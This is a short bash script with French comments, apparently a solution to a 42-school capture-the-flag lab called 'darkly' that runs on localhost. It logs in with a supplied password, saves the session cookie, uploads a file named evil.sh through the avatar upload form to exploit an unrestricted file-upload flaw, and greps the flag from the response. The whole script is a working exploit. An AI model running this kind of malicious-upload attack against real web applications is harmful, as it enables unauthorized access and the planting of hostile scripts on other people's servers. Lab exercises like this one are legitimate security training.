#Se connecter avec le mdp de Benjamin

EMAIL="benjamin@student.42.tech"
LINK="http://localhost:4942"

# Dossier contenant evil.sh (et où sera ecrit cookies.txt). A changer si besoin.
DIR="/c/Users/elodie/42/darkly/upload_flag"

if [ "$#" -ne 1 ]; then
    echo "usage: bash script.sh <mdp>" >&2
    exit 1
fi

#Se connecte sur la session de benjamin en recuperant son token de connection place dans le fichier cookies
curl -c "$DIR/cookies.txt" -i -X POST $LINK/login --data-urlencode "identity=$EMAIL" --data-urlencode "password=$1"

#Fait la requete pour changer d'avatar et en envoie un script a la place
RESP=$(curl -s -i -X POST -b "$DIR/cookies.txt" -F "file=@$DIR/evil.sh" $LINK/upload/avatar)
echo "$RESP"

#Le flag est dans l'en-tete location, on l'extrait
echo
echo "Flag :"
echo "$RESP" | grep -oE "FLAG%7B[A-Za-z0-9_]*%7D" | sed 's/%7B/{/g; s/%7D/}/g'
